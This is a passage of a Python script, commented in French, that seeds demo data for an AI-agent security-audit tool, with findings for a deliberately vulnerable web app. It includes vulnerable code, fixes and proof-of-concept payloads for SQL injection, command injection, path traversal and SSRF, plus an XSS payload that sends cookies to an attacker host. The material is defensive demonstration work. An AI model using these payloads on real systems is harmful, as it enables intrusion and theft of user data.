#!/usr/bin/env python3
"""
Crée les données de démonstration d'un audit par agents
Sert à présenter un exemple de rapport HTML

Créez d'abord le compte de démonstration demo@example.com avec votre propre mot de passe, puis lancez :
cd backend && python -m scripts.create_agent_demo_data
"""

import asyncio
import json
import uuid
import sys
import os
from datetime import datetime, timedelta, timezone

# Ajoute le dossier backend au chemin d'import
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from sqlalchemy.ext.asyncio import create_async_engine, AsyncSession
from sqlalchemy.orm import sessionmaker
from sqlalchemy.future import select

from app.core.config import settings
from app.db.init_db import create_demo_data
from app.models.user import User
from app.models.project import Project
from app.models.agent_task import (
    AgentTask, AgentEvent, AgentFinding, AgentTreeNode, AgentCheckpoint,
    AgentTaskStatus, AgentTaskPhase, AgentEventType,
    VulnerabilitySeverity, VulnerabilityType, FindingStatus
)


# Configuration des données de démonstration
DEMO_PROJECT_NAME = "VulnWebApp - Projet de démonstration sécurité"
DEMO_TASK_NAME = "Audit intelligent des vulnérabilités - Exemple complet"


async def get_or_create_demo_project(db: AsyncSession, user_id: str) -> Project:
    """Récupère ou crée le projet de démonstration"""
    result = await db.execute(
        select(Project).where(Project.name == DEMO_PROJECT_NAME)
    )
    project = result.scalars().first()

    if not project:
        project = Project(
            name=DEMO_PROJECT_NAME,
            description="Application web d'exemple pour présenter l'audit par agents, avec plusieurs vulnérabilités courantes",
            source_type="zip",
            owner_id=user_id,
            is_active=True,
            default_branch="main",
            programming_languages=json.dumps(["Python", "JavaScript", "SQL"]),
            created_at=datetime.now(timezone.utc) - timedelta(days=7),
        )
        db.add(project)
        await db.flush()
        print(f"✓ Projet de démonstration créé : {project.name}")
    else:
        print(f"Le projet de démonstration existe déjà : {project.name}")

    return project


async def create_agent_demo_task(db: AsyncSession, project: Project, user_id: str) -> AgentTask:
    """Crée les données de démonstration de la tâche d'audit"""

    # Vérifie si la tâche existe déjà
    result = await db.execute(
        select(AgentTask).where(AgentTask.name == DEMO_TASK_NAME)
    )
    existing = result.scalars().first()
    if existing:
        print(f"Suppression de la tâche de démonstration existante : {existing.id}")
        await db.delete(existing)
        await db.flush()

    now = datetime.now(timezone.utc)
    task_start = now - timedelta(minutes=15)
    task_end = now - timedelta(minutes=2)

    # Crée la tâche d'agent
    task = AgentTask(
        id=str(uuid.uuid4()),
        project_id=project.id,
        created_by=user_id,
        name=DEMO_TASK_NAME,
        description="Analyse de sécurité complète de VulnWebApp : détection et vérification des vulnérabilités courantes (injection SQL, XSS, injection de commandes, etc.)",
        task_type="agent_audit",

        # Configuration
        audit_scope={"include": ["**/*.py", "**/*.js", "**/*.html"], "exclude": ["tests/*", "node_modules/*"]},
        target_vulnerabilities=["sql_injection", "xss", "command_injection", "path_traversal", "ssrf", "hardcoded_secret"],
        verification_level="sandbox",
        branch_name="main",
        exclude_patterns=["*.test.py", "*.spec.js", "__pycache__/*"],

        # Configuration du LLM
        llm_config={"provider": "openai", "model": "gpt-4", "temperature": 0.1},
        agent_config={"max_depth": 3, "enable_verification": True, "enable_poc_generation": True},
        max_iterations=50,
        token_budget=100000,
        timeout_seconds=1800,

        # État
        status=AgentTaskStatus.COMPLETED,
        current_phase=AgentTaskPhase.REPORTING,
        current_step="Rapport généré",

        # Statistiques d'avancement
        total_files=48,
        indexed_files=48,
        analyzed_files=48,
        total_chunks=156,

        # Statistiques des agents
        total_iterations=32,
        tool_calls_count=87,
        tokens_used=45680,

        # Statistiques des résultats
        findings_count=8,
        verified_count=6,
        false_positive_count=1,

        # Statistiques par gravité
        critical_count=2,
        high_count=3,
        medium_count=2,
        low_count=1,

        # Notes
        quality_score=72.5,
        security_score=35.8,

        # Plan d'audit
        audit_plan={
            "phases": [
                {"name": "Indexation du code", "description": "Créer l'index vectoriel du code pour la recherche sémantique"},
                {"name": "Identification des points d'entrée", "description": "Repérer les entrées utilisateur et les API sensibles"},
                {"name": "Recherche de motifs vulnérables", "description": "Détecter à partir de motifs de vulnérabilités connus"},
                {"name": "Analyse des flux de données", "description": "Suivre les données non fiables et vérifier que la vulnérabilité est atteignable"},
                {"name": "Vérification en bac à sable", "description": "Vérifier l'exploitabilité dans un environnement isolé"},
                {"name": "Génération de PoC", "description": "Produire une preuve de concept pour les vulnérabilités vérifiées"},
            ],
            "focus_areas": ["Module d'authentification", "Requêtes à la base de données", "Envoi de fichiers", "Points d'accès API"],
        },

        # Horodatages
        created_at=task_start - timedelta(minutes=1),
        started_at=task_start,
        completed_at=task_end,
    )

    db.add(task)
    await db.flush()
    print(f"✓ Tâche d'agent créée : {task.id}")

    return task


async def create_agent_events(db: AsyncSession, task: AgentTask) -> list:
    """Crée le flux d'événements des agents"""

    events = []
    base_time = task.started_at
    sequence = 0

    def add_event(event_type: str, message: str, phase: str = None,
                  tool_name: str = None, tool_input: dict = None,
                  tool_output: dict = None, tool_duration_ms: int = None,
                  finding_id: str = None, tokens_used: int = 0,
                  metadata: dict = None, time_offset_seconds: int = 0):
        nonlocal sequence
        sequence += 1
        event = AgentEvent(
            id=str(uuid.uuid4()),
            task_id=task.id,
            event_type=event_type,
            phase=phase,
            message=message,
            tool_name=tool_name,
            tool_input=tool_input,
            tool_output=tool_output,
            tool_duration_ms=tool_duration_ms,
            finding_id=finding_id,
            tokens_used=tokens_used,
            event_metadata=metadata,
            sequence=sequence,
            created_at=base_time + timedelta(seconds=time_offset_seconds),
        )
        events.append(event)
        return event

    # ========== Démarrage de la tâche ==========
    add_event(
        AgentEventType.TASK_START,
        "Tâche d'audit démarrée, recherche de vulnérabilités en cours",
        metadata={"target_vulnerabilities": task.target_vulnerabilities},
        time_offset_seconds=0
    )

    # ========== Phase de planification ==========
    add_event(
        AgentEventType.PHASE_START,
        "Début de la planification - Analyse de la structure du projet et choix de la stratégie d'audit",
        phase=AgentTaskPhase.PLANNING,
        time_offset_seconds=5
    )

    add_event(
        AgentEventType.THINKING,
        "Analyse de la structure : application web Flask avec authentification, accès à la base de données et gestion de fichiers. Priorité aux vulnérabilités à haut risque : injection SQL, XSS et injection de commandes.",
        phase=AgentTaskPhase.PLANNING,
        tokens_used=450,
        time_offset_seconds=10
    )

    add_event(
        AgentEventType.PLANNING,
        "Plan d'audit : 1) Indexer le code 2) Identifier les points d'entrée 3) Rechercher les motifs vulnérables 4) Analyser les flux de données 5) Vérifier en bac à sable 6) Générer le rapport",
        phase=AgentTaskPhase.PLANNING,
        tokens_used=380,
        time_offset_seconds=15
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Planification terminée, 12 points de contrôle prioritaires identifiés",
        phase=AgentTaskPhase.PLANNING,
        time_offset_seconds=20
    )

    # ========== Phase d'indexation ==========
    add_event(
        AgentEventType.PHASE_START,
        "Début de l'indexation - Construction de l'index vectoriel du code",
        phase=AgentTaskPhase.INDEXING,
        time_offset_seconds=25
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "Appel de l'outil d'indexation RAG sur les fichiers source",
        phase=AgentTaskPhase.INDEXING,
        tool_name="rag_index",
        tool_input={"paths": ["app/", "routes/", "models/", "utils/"], "chunk_size": 1500},
        time_offset_seconds=30
    )

    add_event(
        AgentEventType.RAG_RESULT,
        "Indexation du code terminée : 48 fichiers, 156 blocs de code, dimension vectorielle 1536",
        phase=AgentTaskPhase.INDEXING,
        tool_name="rag_index",
        tool_output={"files_indexed": 48, "chunks_created": 156, "vector_dim": 1536},
        tool_duration_ms=8500,
        time_offset_seconds=45
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Phase d'indexation terminée",
        phase=AgentTaskPhase.INDEXING,
        time_offset_seconds=50
    )

    # ========== Phase d'analyse ==========
    add_event(
        AgentEventType.PHASE_START,
        "Début de l'analyse - Détection des vulnérabilités",
        phase=AgentTaskPhase.ANALYSIS,
        time_offset_seconds=55
    )

    # Détection des injections SQL
    add_event(
        AgentEventType.THINKING,
        "Recherche d'injections SQL : examen des requêtes à la base et des entrées utilisateur concaténées dans du SQL",
        phase=AgentTaskPhase.ANALYSIS,
        tokens_used=320,
        time_offset_seconds=60
    )

    add_event(
        AgentEventType.RAG_QUERY,
        "Recherche sémantique : requêtes SQL et traitement des entrées utilisateur",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="rag_search",
        tool_input={"query": "SQL query user input parameter database execute", "top_k": 10},
        time_offset_seconds=65
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "Lecture du fichier : app/routes/user.py",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="read_file",
        tool_input={"path": "app/routes/user.py", "start_line": 45, "end_line": 80},
        time_offset_seconds=70
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Injection SQL détectée [Critical]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "sql_injection", "severity": "critical", "file": "app/routes/user.py", "line": 52},
        time_offset_seconds=80
    )

    # Détection des XSS
    add_event(
        AgentEventType.THINKING,
        "Recherche de failles XSS : examen du rendu HTML et de l'affichage des entrées utilisateur",
        phase=AgentTaskPhase.ANALYSIS,
        tokens_used=280,
        time_offset_seconds=120
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "Lecture du fichier : app/templates/comment.html",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="read_file",
        tool_input={"path": "app/templates/comment.html"},
        time_offset_seconds=130
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Faille XSS stockée détectée [High]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "xss", "severity": "high", "file": "app/templates/comment.html", "line": 28},
        time_offset_seconds=145
    )

    # Détection des injections de commandes
    add_event(
        AgentEventType.RAG_QUERY,
        "Recherche sémantique : exécution de commandes système",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="rag_search",
        tool_input={"query": "os.system subprocess shell command execute", "top_k": 10},
        time_offset_seconds=180
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Injection de commandes détectée [Critical]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "command_injection", "severity": "critical", "file": "app/utils/backup.py", "line": 34},
        time_offset_seconds=210
    )

    # Détection des traversées de répertoires
    add_event(
        AgentEventType.TOOL_CALL,
        "Analyse du code de gestion des fichiers",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="analyze_code",
        tool_input={"pattern": "file path user input", "scope": "app/routes/"},
        time_offset_seconds=250
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Traversée de répertoires détectée [High]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "path_traversal", "severity": "high", "file": "app/routes/download.py", "line": 18},
        time_offset_seconds=280
    )

    # Détection des SSRF
    add_event(
        AgentEventType.FINDING_NEW,
        "Faille SSRF détectée [High]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "ssrf", "severity": "high", "file": "app/routes/proxy.py", "line": 42},
        time_offset_seconds=320
    )

    # Détection des clés codées en dur
    add_event(
        AgentEventType.TOOL_CALL,
        "Recherche de clés codées en dur et d'informations sensibles",
        phase=AgentTaskPhase.ANALYSIS,
        tool_name="secret_scan",
        tool_input={"patterns": ["api_key", "password", "secret", "token"]},
        time_offset_seconds=360
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Clé d'API codée en dur détectée [Medium]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "hardcoded_secret", "severity": "medium", "file": "app/config.py", "line": 15},
        time_offset_seconds=380
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Configuration de chiffrement faible détectée [Medium]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "weak_crypto", "severity": "medium", "file": "app/utils/crypto.py", "line": 8},
        time_offset_seconds=400
    )

    add_event(
        AgentEventType.FINDING_NEW,
        "Mode débogage resté actif [Low]",
        phase=AgentTaskPhase.ANALYSIS,
        metadata={"vulnerability_type": "security_misconfiguration", "severity": "low", "file": "app/__init__.py", "line": 25},
        time_offset_seconds=420
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Analyse terminée, 8 vulnérabilités potentielles détectées",
        phase=AgentTaskPhase.ANALYSIS,
        time_offset_seconds=450
    )

    # ========== Phase de vérification ==========
    add_event(
        AgentEventType.PHASE_START,
        "Début de la vérification - Contrôle des vulnérabilités en bac à sable",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=460
    )

    # Vérification de l'injection SQL
    add_event(
        AgentEventType.SANDBOX_START,
        "Démarrage du bac à sable pour vérifier l'injection SQL",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        time_offset_seconds=470
    )

    add_event(
        AgentEventType.SANDBOX_EXEC,
        "Exécution du PoC d'injection SQL : ' OR '1'='1' --",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "' OR '1'='1' --", "target": "/api/user/search?name="},
        time_offset_seconds=480
    )

    add_event(
        AgentEventType.SANDBOX_RESULT,
        "Injection SQL vérifiée - Authentification contournée, données de tous les utilisateurs obtenues",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_output={"success": True, "response_code": 200, "data_leaked": True},
        tool_duration_ms=1200,
        time_offset_seconds=490
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "Injection SQL vérifiée [Critical]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=495
    )

    # Vérification de l'injection de commandes
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "Exécution du PoC d'injection de commandes : ; id; whoami",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "; id; whoami", "target": "/api/backup?filename="},
        time_offset_seconds=520
    )

    add_event(
        AgentEventType.SANDBOX_RESULT,
        "Injection de commandes vérifiée - Commandes système arbitraires exécutées",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_output={"success": True, "output": "uid=1000(www-data) gid=1000(www-data)"},
        tool_duration_ms=800,
        time_offset_seconds=535
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "Injection de commandes vérifiée [Critical]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=540
    )

    # Vérification de la faille XSS
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "Exécution du PoC XSS : <script>alert('XSS')</script>",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "<script>alert('XSS')</script>", "target": "/api/comment"},
        time_offset_seconds=560
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "Faille XSS stockée vérifiée [High]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=580
    )

    # Vérification de la traversée de répertoires
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "Exécution du PoC de traversée de répertoires : ../../../etc/passwd",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "../../../etc/passwd", "target": "/api/download?file="},
        time_offset_seconds=600
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "Traversée de répertoires vérifiée [High]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=620
    )

    # Vérification de la faille SSRF
    add_event(
        AgentEventType.SANDBOX_EXEC,
        "Exécution du PoC SSRF : http://169.254.169.254/latest/meta-data/",
        phase=AgentTaskPhase.VERIFICATION,
        tool_name="sandbox",
        tool_input={"payload": "http://169.254.169.254/latest/meta-data/", "target": "/api/proxy?url="},
        time_offset_seconds=640
    )

    add_event(
        AgentEventType.FINDING_VERIFIED,
        "Faille SSRF vérifiée [High]",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=660
    )

    # Élimination des faux positifs
    add_event(
        AgentEventType.THINKING,
        "Vérification de la clé codée en dur : configuration de test ou d'exemple ?",
        phase=AgentTaskPhase.VERIFICATION,
        tokens_used=180,
        time_offset_seconds=680
    )

    add_event(
        AgentEventType.FINDING_FALSE_POSITIVE,
        "Clé codée en dur : faux positif - Le fichier est un modèle de configuration",
        phase=AgentTaskPhase.VERIFICATION,
        metadata={"reason": "File is example configuration template, not production code"},
        time_offset_seconds=700
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Vérification terminée : 6 vulnérabilités vérifiées, 1 faux positif écarté",
        phase=AgentTaskPhase.VERIFICATION,
        time_offset_seconds=720
    )

    # ========== Phase de rapport ==========
    add_event(
        AgentEventType.PHASE_START,
        "Début du rapport - Génération du rapport d'audit de sécurité",
        phase=AgentTaskPhase.REPORTING,
        time_offset_seconds=730
    )

    add_event(
        AgentEventType.TOOL_CALL,
        "Rédaction du détail des vulnérabilités et des corrections proposées",
        phase=AgentTaskPhase.REPORTING,
        tool_name="generate_report",
        tool_input={"format": "html", "include_poc": True, "include_fix": True},
        time_offset_seconds=740
    )

    add_event(
        AgentEventType.INFO,
        "Rapport généré : 8 résultats, 6 vulnérabilités vérifiées, corrections détaillées et code des PoC",
        phase=AgentTaskPhase.REPORTING,
        time_offset_seconds=760
    )

    add_event(
        AgentEventType.PHASE_COMPLETE,
        "Phase de rapport terminée",
        phase=AgentTaskPhase.REPORTING,
        time_offset_seconds=770
    )

    # ========== Fin de la tâche ==========
    add_event(
        AgentEventType.TASK_COMPLETE,
        "Audit terminé ! 8 problèmes de sécurité détectés : 2 critiques, 3 élevés, 2 moyens et 1 faible",
        metadata={
            "total_findings": 8,
            "verified": 6,
            "false_positives": 1,
            "severity_distribution": {"critical": 2, "high": 3, "medium": 2, "low": 1},
            "duration_seconds": 780,
            "tokens_used": 45680,
        },
        time_offset_seconds=780
    )

    # Enregistre les événements en lot
    for event in events:
        db.add(event)

    await db.flush()
    print(f"✓ {len(events)} événements d'agent créés")

    return events


async def create_agent_findings(db: AsyncSession, task: AgentTask) -> list:
    """Crée les vulnérabilités trouvées par les agents"""

    findings_data = [
        {
            "vulnerability_type": VulnerabilityType.SQL_INJECTION,
            "severity": VulnerabilitySeverity.CRITICAL,
            "title": "Injection SQL dans la recherche d'utilisateurs",
            "description": "Dans /api/user/search, le paramètre name fourni par l'utilisateur est concaténé directement dans la requête SQL, sans filtrage ni paramétrage. Un attaquant peut exécuter des instructions SQL arbitraires avec une entrée malveillante.",
            "file_path": "app/routes/user.py",
            "line_start": 52,
            "line_end": 58,
            "function_name": "search_user",
            "code_snippet": '''@app.route('/api/user/search')
def search_user():
    name = request.args.get('name', '')
    # Danger : entrée utilisateur concaténée directement dans le SQL
    query = f"SELECT * FROM users WHERE name LIKE '%{name}%'"
    result = db.execute(query)
    return jsonify(result.fetchall())''',
            "source": "request.args.get('name')",
            "sink": "db.execute(query)",
            "dataflow_path": [
                {"step": 1, "location": "line 54", "description": "L'entrée utilisateur est lue avec request.args.get()"},
                {"step": 2, "location": "line 56", "description": "L'entrée utilisateur est concaténée dans la chaîne SQL"},
                {"step": 3, "location": "line 57", "description": "La requête SQL obtenue est exécutée"},
            ],
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Vérification en bac à sable - Injection SQL exécutée avec succès",
            "verification_result": {"success": True, "payload": "' OR '1'='1' --", "impact": "Contournement de l'authentification et accès aux données de tous les utilisateurs"},
            "has_poc": True,
            "poc_code": '''import requests

# PoC d'injection SQL
target_url = "http://target.com/api/user/search"

# Charge utile : contourne le filtre pour obtenir tous les utilisateurs
payload = "' OR '1'='1' --"

response = requests.get(target_url, params={"name": payload})
print(f"Status: {response.status_code}")
print(f"Data: {response.json()}")

# Résultat attendu : tous les utilisateurs, et pas seulement ceux qui correspondent à la recherche''',
            "poc_description": "Injecte du SQL dans le paramètre name pour contourner le filtre et obtenir tous les utilisateurs de la base",
            "poc_steps": [
                "Ouvrir l'URL cible : /api/user/search?name=' OR '1'='1' --",
                "Observer la réponse : elle doit contenir tous les utilisateurs",
                "Pour aller plus loin : tenter une injection UNION pour lire d'autres tables",
            ],
            "suggestion": "Utiliser des requêtes paramétrées ou un ORM pour empêcher l'injection SQL",
            "fix_code": '''@app.route('/api/user/search')
def search_user():
    name = request.args.get('name', '')
    # Correction : requête paramétrée
    query = "SELECT * FROM users WHERE name LIKE :name"
    result = db.execute(query, {"name": f"%{name}%"})
    return jsonify(result.fetchall())''',
            "fix_description": "Utiliser les requêtes paramétrées de SQLAlchemy et passer l'entrée utilisateur en paramètre au lieu de la concaténer dans le SQL",
            "references": [
                {"type": "CWE", "id": "CWE-89", "url": "https://cwe.mitre.org/data/definitions/89.html"},
                {"type": "OWASP", "id": "A03:2021", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
            ],
            "ai_explanation": "C'est une injection SQL classique. Le code concatène l'entrée utilisateur dans la requête SQL sans échappement ni paramétrage. Avec des caractères spéciaux, comme l'apostrophe, un attaquant peut fermer l'instruction d'origine puis injecter son propre code SQL.",
            "ai_confidence": 0.98,
            "xai_what": "L'injection SQL consiste à insérer du code SQL malveillant dans un champ de saisie pour manipuler les requêtes à la base de données.",
            "xai_why": "La vulnérabilité existe parce que l'entrée utilisateur est concaténée dans le SQL, sans requête paramétrée ni validation.",
            "xai_how": "Un attaquant peut saisir ' OR '1'='1' -- dans le paramètre name pour contourner le filtre, ou utiliser UNION SELECT pour lire d'autres tables.",
            "xai_impact": "Un attaquant peut : 1) contourner l'authentification 2) lire des données sensibles 3) modifier ou supprimer des données 4) dans certains cas, exécuter des commandes système.",
            "cvss_score": 9.8,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            "tags": ["owasp-top10", "injection", "database", "authentication-bypass"],
        },
        {
            "vulnerability_type": VulnerabilityType.COMMAND_INJECTION,
            "severity": VulnerabilitySeverity.CRITICAL,
            "title": "Injection de commandes dans la fonction de sauvegarde",
            "description": "Dans la fonction de sauvegarde, le nom de fichier fourni par l'utilisateur est transmis directement à os.system(). Un attaquant peut injecter des commandes système arbitraires avec un séparateur (comme ; ou |).",
            "file_path": "app/utils/backup.py",
            "line_start": 34,
            "line_end": 40,
            "function_name": "create_backup",
            "code_snippet": '''def create_backup(filename):
    """Crée un fichier de sauvegarde"""
    # Danger : entrée utilisateur transmise directement à une commande système
    backup_path = f"/backups/{filename}.tar.gz"
    cmd = f"tar -czf {backup_path} /data/"
    os.system(cmd)  # Risque d'injection de commandes
    return backup_path''',
            "source": "paramètre filename",
            "sink": "os.system(cmd)",
            "dataflow_path": [
                {"step": 1, "location": "line 34", "description": "Le paramètre filename vient de l'extérieur"},
                {"step": 2, "location": "line 36", "description": "filename est concaténé dans la commande shell"},
                {"step": 3, "location": "line 37", "description": "La commande est exécutée par os.system()"},
            ],
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Vérification en bac à sable - Commande arbitraire exécutée avec succès",
            "verification_result": {"success": True, "payload": "; id; whoami", "output": "uid=1000(www-data)"},
            "has_poc": True,
            "poc_code": '''import requests

# PoC d'injection de commandes
target_url = "http://target.com/api/backup"

# Charge utile : injecte des commandes système
payload = "test; id; cat /etc/passwd"

response = requests.post(target_url, json={"filename": payload})
print(f"Response: {response.text}")

# Résultat attendu : le serveur exécute les commandes id et cat /etc/passwd''',
            "poc_description": "Injecte un point-virgule et des commandes système dans le paramètre filename pour exécuter du code arbitraire sur le serveur",
            "poc_steps": [
                "Construire un filename malveillant : test; id; cat /etc/passwd",
                "Envoyer la requête à /api/backup",
                "Observer le résultat des commandes dans la réponse ou les journaux du serveur",
            ],
            "suggestion": "Remplacer os.system() par le module subprocess sans shell=True, et valider strictement les entrées avec une liste blanche",
            "fix_code": '''import subprocess
import re

def create_backup(filename):
    """Crée un fichier de sauvegarde - version sécurisée"""
    # Correction : n'accepter que des caractères sûrs dans le nom de fichier
    if not re.match(r'^[a-zA-Z0-9_-]+$', filename):
        raise ValueError("Invalid filename")

    backup_path = f"/backups/{filename}.tar.gz"
    # Correction : utiliser subprocess avec une liste d'arguments
    subprocess.run(
        ["tar", "-czf", backup_path, "/data/"],
        check=True,
        shell=False  # Désactive le shell
    )
    return backup_path''',
            "fix_description": "1) Vérifier avec une expression régulière que le nom de fichier ne contient que des caractères sûrs 2) Remplacer os.system() par subprocess.run() 3) Désactiver le shell et passer les arguments sous forme de liste",
            "references": [
                {"type": "CWE", "id": "CWE-78", "url": "https://cwe.mitre.org/data/definitions/78.html"},
                {"type": "OWASP", "id": "A03:2021", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
            ],
            "ai_explanation": "C'est une injection de commandes grave. os.system() exécute la commande dans un shell. Quand l'entrée utilisateur est concaténée dans la commande, un attaquant peut ajouter d'autres commandes avec les caractères spéciaux du shell (comme ;, | ou &&).",
            "ai_confidence": 0.99,
            "xai_what": "L'injection de commandes permet à un attaquant d'exécuter des commandes arbitraires sur le système cible.",
            "xai_why": "La vulnérabilité existe parce que l'entrée utilisateur est concaténée dans une commande shell, sans filtrage ni échappement.",
            "xai_how": "Un attaquant peut saisir ; rm -rf / dans le paramètre filename pour supprimer les fichiers du serveur, ou lancer un shell inversé pour en prendre le contrôle.",
            "xai_impact": "Contrôle total du serveur : lecture de fichiers sensibles, installation de portes dérobées, déplacement latéral, vol de données, interruption de service, etc.",
            "cvss_score": 10.0,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
            "tags": ["owasp-top10", "injection", "rce", "critical"],
        },
        {
            "vulnerability_type": VulnerabilityType.XSS,
            "severity": VulnerabilitySeverity.HIGH,
            "title": "Faille XSS stockée dans les commentaires",
            "description": "Les commentaires des utilisateurs sont affichés sans échappement HTML. Un attaquant peut y injecter du code JavaScript malveillant, exécuté quand d'autres utilisateurs consultent les commentaires.",
            "file_path": "app/templates/comment.html",
            "line_start": 28,
            "line_end": 32,
            "function_name": None,
            "code_snippet": '''<div class="comment-list">
    {% for comment in comments %}
    <div class="comment-item">
        <p class="comment-content">{{ comment.content | safe }}</p>
        <!-- Danger : le filtre safe désactive l'échappement automatique -->
    </div>
    {% endfor %}
</div>''',
            "source": "comment.content (commentaire envoyé par l'utilisateur)",
            "sink": "{{ comment.content | safe }}",
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Vérification en bac à sable - Charge utile XSS exécutée avec succès",
            "verification_result": {"success": True, "payload": "<script>alert('XSS')</script>"},
            "has_poc": True,
            "poc_code": """import requests

# PoC de XSS stockée
target_url = "http://target.com/api/comment"

# Charge utile : vole le cookie de l'utilisateur
payload = '<script>fetch("https://attacker.com/steal?cookie="+document.cookie)</script>'

response = requests.post(target_url, json={"content": payload})
print(f"Comment posted: {response.status_code}")

# Le script malveillant s'exécute quand un autre utilisateur ouvre la page des commentaires""",
            "poc_description": "Injecte du JavaScript dans un commentaire pour voler le cookie des utilisateurs qui consultent la page",
            "suggestion": "Retirer le filtre safe pour que Jinja2 échappe automatiquement les caractères HTML spéciaux",
            "fix_code": '''<div class="comment-list">
    {% for comment in comments %}
    <div class="comment-item">
        <!-- Correction : filtre safe retiré, échappement automatique -->
        <p class="comment-content">{{ comment.content }}</p>
    </div>
    {% endfor %}
</div>''',
            "fix_description": "Retirer le filtre | safe pour que Jinja2 échappe automatiquement le contenu des utilisateurs",
            "references": [
                {"type": "CWE", "id": "CWE-79", "url": "https://cwe.mitre.org/data/definitions/79.html"},
                {"type": "OWASP", "id": "A03:2021", "url": "https://owasp.org/Top10/A03_2021-Injection/"},
            ],
            "ai_confidence": 0.96,
            "xai_what": "Dans une XSS stockée, un script malveillant est enregistré sur le serveur cible et s'exécute automatiquement quand un utilisateur ouvre la page qui le contient.",
            "xai_why": "La vulnérabilité existe parce que le modèle utilise le filtre safe, qui désactive l'échappement HTML automatique de Jinja2.",
            "xai_how": "L'attaquant envoie un commentaire contenant une balise <script>. Le script s'exécute dans le navigateur des utilisateurs qui lisent les commentaires.",
            "xai_impact": "Vol de session, hameçonnage, redirection malveillante, enregistrement des frappes, minage de cryptomonnaie, etc.",
            "cvss_score": 8.1,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N",
            "tags": ["owasp-top10", "xss", "stored-xss", "frontend"],
        },
        {
            "vulnerability_type": VulnerabilityType.PATH_TRAVERSAL,
            "severity": VulnerabilitySeverity.HIGH,
            "title": "Traversée de répertoires dans le téléchargement de fichiers",
            "description": "Le chemin du fichier est construit directement avec le nom fourni par l'utilisateur, sans vérifier qu'il reste dans le dossier autorisé. Un attaquant peut lire n'importe quel fichier avec des séquences ../.",
            "file_path": "app/routes/download.py",
            "line_start": 18,
            "line_end": 26,
            "function_name": "download_file",
            "code_snippet": '''@app.route('/api/download')
def download_file():
    filename = request.args.get('file')
    # Danger : chemin construit directement avec l'entrée utilisateur
    file_path = os.path.join('/uploads/', filename)

    if os.path.exists(file_path):
        return send_file(file_path)
    return "File not found", 404''',
            "source": "request.args.get('file')",
            "sink": "send_file(file_path)",
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Vérification en bac à sable - Lecture de /etc/passwd réussie",
            "verification_result": {"success": True, "payload": "../../../etc/passwd", "file_read": True},
            "has_poc": True,
            "poc_code": '''import requests

# PoC de traversée de répertoires
target_url = "http://target.com/api/download"

# Charge utile : lit des fichiers système sensibles
payload = "../../../etc/passwd"

response = requests.get(target_url, params={"file": payload})
print(f"File content:\\n{response.text}")''',
            "suggestion": "Résoudre le chemin avec os.path.realpath(), puis vérifier qu'il se trouve dans le dossier autorisé",
            "fix_code": '''import os
from pathlib import Path

UPLOAD_DIR = Path('/uploads/').resolve()

@app.route('/api/download')
def download_file():
    filename = request.args.get('file')

    # Correction : résoudre le chemin réel et le vérifier
    file_path = (UPLOAD_DIR / filename).resolve()

    # S'assure que le fichier est dans le dossier autorisé
